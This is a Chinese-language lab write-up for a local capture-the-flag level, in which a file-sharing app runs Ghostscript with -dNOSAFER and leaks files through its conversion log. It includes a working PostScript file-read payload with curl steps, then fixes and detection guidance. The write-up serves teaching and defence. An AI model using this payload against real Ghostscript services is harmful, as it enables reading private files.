# 第 37 关 · Prism Delivery 对外分享（单容器）WriteUp

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Prism Delivery（对外文件分享平台，四站点：打印队列 / 邮件附件网关 / Wiki 媒体库 / 样例预览） |
| 栈 | Python 3.13 + GPL Ghostscript 10.05.1（Debian bookworm），同容器多进程 |
| 镜像 | `upload-labs-next/prism-37-single:1` |
| 端口 | 宿主 `127.0.0.1:18037 → 8080`（网关统一入口）；容器内四站 8081–8084 |
| 站点入口 | `/print/`、`/mail/`、`/wiki/`、`/lab/` |
| flag | `/flag`，root 444，无换行；由 `LAB_FLAG` 注入 |
| 验收 | `bash systems/prism-delivery/levels/37-outbound-share-singleContainer/checks/solve.sh` |
| 目录 | `systems/prism-delivery/levels/37-outbound-share-singleContainer/` |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18037 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f systems/prism-delivery/levels/37-outbound-share-singleContainer/docker/docker-compose.yaml up -d --build
# 入口 http://127.0.0.1:18037/ ，四站 /print/ /mail/ /wiki/ /lab/
docker compose -f systems/prism-delivery/levels/37-outbound-share-singleContainer/docker/docker-compose.yaml down -v
```

本单镜像变体把原「四业务容器 + 一个收紧内核对照容器」合并为一个容器，构建上下文仍为 `systems/prism-delivery`：

- `docker/entrypoint.sh` 写入 `/flag`（444 root），为四站分别建 `/data/prism/{print,mail,wiki,lab}/jobs`，以 `prism` 用户启动四个 `prism.py`（`HOST_TYPE` 区分品牌，`PRISM_PORT` 8081–8084，`PRISM_DATA` 分目录，`BASE_PATH` 为各自前缀）。
- `docker/gateway.py` 监听 8080：`/` 返回四站入口页，`/print|/mail|/wiki|/lab` 剥前缀后转发到对应回环端口，其余 404；`/healthz` 返回 `ok`。
- 四站业务代码复用 `../37-outbound-share/src/prism.py`；本变体 `src/prism.py` 增加 `BASE_PATH`：`with_base()` 给页面内站内绝对链接统一加前缀，POST 成功后的 303 `Location` 也带前缀。
- 原关的收紧内核对照容器（37-print-safe，`-dSAFER`）按 singleContainer 变体约定不携带；其 `invalidfileaccess` 结论来自原关同一镜像的实测。

容器约束：仅绑定回环；`mem_limit` 1 GB、`cpus` 1.5、`no-new-privileges`（四站共用同一配额）。

```bash
LAB_PORT=18037 bash systems/prism-delivery/levels/37-outbound-share-singleContainer/checks/solve.sh
```

## 3. 业务链路

每站同一形态、不同业务语言：首页（品牌与统计）→ 提交 `.ps` 文件（须以 `%!PS` 开头、≤2 MB）→ 渲染内核生成版面预览（`preview.png`）与转换日志（`convert.log`）→ 详情页查看预览与日志、下载日志。

内核调用（`src/prism.py` `run_kernel()`）：`gs -dNOSAFER -dBATCH -dNOPAUSE -sDEVICE=png16m -r72 -sOutputFile=<预览> <输入>`，gs 的 stdout/stderr 写入转换日志。四站数据目录彼此独立，任务 ID 带 `HOST_TYPE` 前缀，跨站读取预览/日志均 404。

正常玩家路径：进入任一站点 → 选择 `.ps` → 提交 → 详情页看到「完成」、预览图与转换日志。

## 4. 相关源码

- `systems/prism-delivery/levels/37-outbound-share-singleContainer/src/prism.py`
  - `run_kernel()`：组装 gs 参数；`GS_MODE=legacy` 对应 `-dNOSAFER`
  - `do_POST(/submit)`：扩展名、大小、`%!PS` 开头三项产品级校验（不审计 PostScript 内容）
  - `page_job()` / `/logs/<id>.log`：转换日志回显（HTML 转义后展示，日志原文可下载）
  - `with_base()`：单容器变体新增，给站内绝对链接加 `BASE_PATH` 前缀
- `systems/prism-delivery/levels/37-outbound-share-singleContainer/docker/gateway.py`
  - `ROUTES`：四个前缀到回环端口的映射；`split_prefix()` 按首段选站
  - `_proxy()`：读全 body（≤8 MB）→ 剥前缀转发 → 复制状态、`Location`、`Content-Type` 与响应体
- `systems/prism-delivery/levels/37-outbound-share-singleContainer/docker/entrypoint.sh`：flag 注入、四站进程与网关启动

## 5. 根因

Ghostscript 自 9.50 起默认 SAFER，但四个站点的历史转换脚本显式携带 `-dNOSAFER`：PostScript 的 `file`/`readstring`/`print` 操作符因此可读取渲染进程可达的任意文件并写入标准输出。应用把 gs 的 stdout 原样收录为「转换日志」并对外展示，文件内容经日志页带出。

上传校验（扩展名、`%!PS` 头）只管文件格式，不审计脚本内容，越过了「上传的是文档」与「文档是可执行脚本」之间的边界。四站共用同一渲染内核，单容器合并没有改变这一链路：四个进程都调用同一个带 `-dNOSAFER` 的 gs。

一句话：**`-dNOSAFER` 让 PostScript 的文件操作落到渲染进程的整个文件系统，而转换日志把 gs 输出原样搬到了 Web 上。**

## 6. 复现步骤

```bash
cat > /tmp/read.ps <<'EOF'
%!PS-Adobe-3.0
/in (/flag) (r) file def
/buf 4096 string def
{ in buf readstring print not { in closefile exit } if } loop showpage
EOF
BASE=http://127.0.0.1:18037
loc=$(curl -s -o /dev/null -w "%{redirect_url}" -F "file=@/tmp/read.ps" $BASE/print/submit)
id=${loc##*id=}
curl -s "$BASE/print/logs/$id.log"    # 日志中含 /flag 内容
# /mail、/wiki、/lab 前缀同一文件同样成立
```

注意 PostScript 细节：`readstring` 在文件尾返回 `(余量) false`，false 分支若不再 `print` 一次会丢掉最后一段（初版载荷因此读不到小文件）。

## 7. flag 获取与验证

`GET /<site>/logs/<任务>.log` 中含 `/flag` 内容。`checks/solve.sh` 对四站分别断言日志精确包含期望 flag，另以 `/etc/hostname` 载荷佐证任意文件读取，并断言：四站品牌与正常业务、跨站预览/日志 404、非 `.ps`/非 `%!PS`/超大文件拒绝、`/flag` 直连 404、日志路径穿越 404、页面无剧透、重置后利用仍成立、测后无容器与数据卷残留。

实测：`PASS 50，FAIL 0`。

## 8. 修复建议

1. 渲染调用一律使用 `-dSAFER`（原关对照容器配置），并追加容器/seccomp 层的文件系统隔离；
2. 转换日志对外展示前过滤敏感内容，或仅保存于内部审计；
3. 上传侧审计 PostScript 危险操作符（`file`、`%pipe%`、`renamefile`、`deletefile`）；
4. 跟踪 Ghostscript 安全公告，及时升级；
5. 单容器合并后应确认四站进程的权限边界：本变体四站同 UID，任一站点被攻破即等同其余三站，生产环境应按站点拆权限或拆容器。

## 9. 与真实来源的差异声明

- 研究台账锚点为 Upload2Shell 研究者路径与 CVE-2026-65640（WordPress 相关）；**研究者数据非本项目实测，CVE 记录本次未能逐字核验**，不声称真实 CVE 复现。
- 实现机制为 Ghostscript 10.05.1 上实测的 `-dNOSAFER` 任意文件读取（真实 GS 行为），与「统一 GS 脆弱内核经四宿主各自调用路径」的规格一致；四宿主为自建业务界面，未复制任何真实产品代码与商标。
- 原关的收紧内核对照容器（37-print-safe）按 singleContainer 变体约定不携带；其 `-dSAFER` 下 `invalidfileaccess` 的 404/无 flag 结论来自原关同一镜像实测。
- **部署差异**：原关为四业务容器 + 一对照容器，各站点独立端口（18737–18741）；本变体合并为单容器，四站以路径前缀 `/print`、`/mail`、`/wiki`、`/lab` 暴露在 18037，网关剥前缀转发。业务链路、`-dNOSAFER` 调用与日志外带路径不变。
- GS 10.05.1 < 10.08.0 的版本事实仅作记录，不据此声称特定 CVE 可利用。

## 10. 检测与防御视角

- 审计命令行中的 `-dNOSAFER` / `-dNODISPLAY` 等危险参数；
- 监控 gs 子进程读取工作目录外文件的行为；
- 日志通道是数据外泄的高危面：任何回显子进程 stdout 的功能都应视为对外接口；
- 单容器多站点部署时，网关的路径前缀映射应做严格的首段匹配（本关要求 `/print` 或 `/print/`，避免 `/printfoo` 串站），并限制请求体大小（本关 8 MB）。
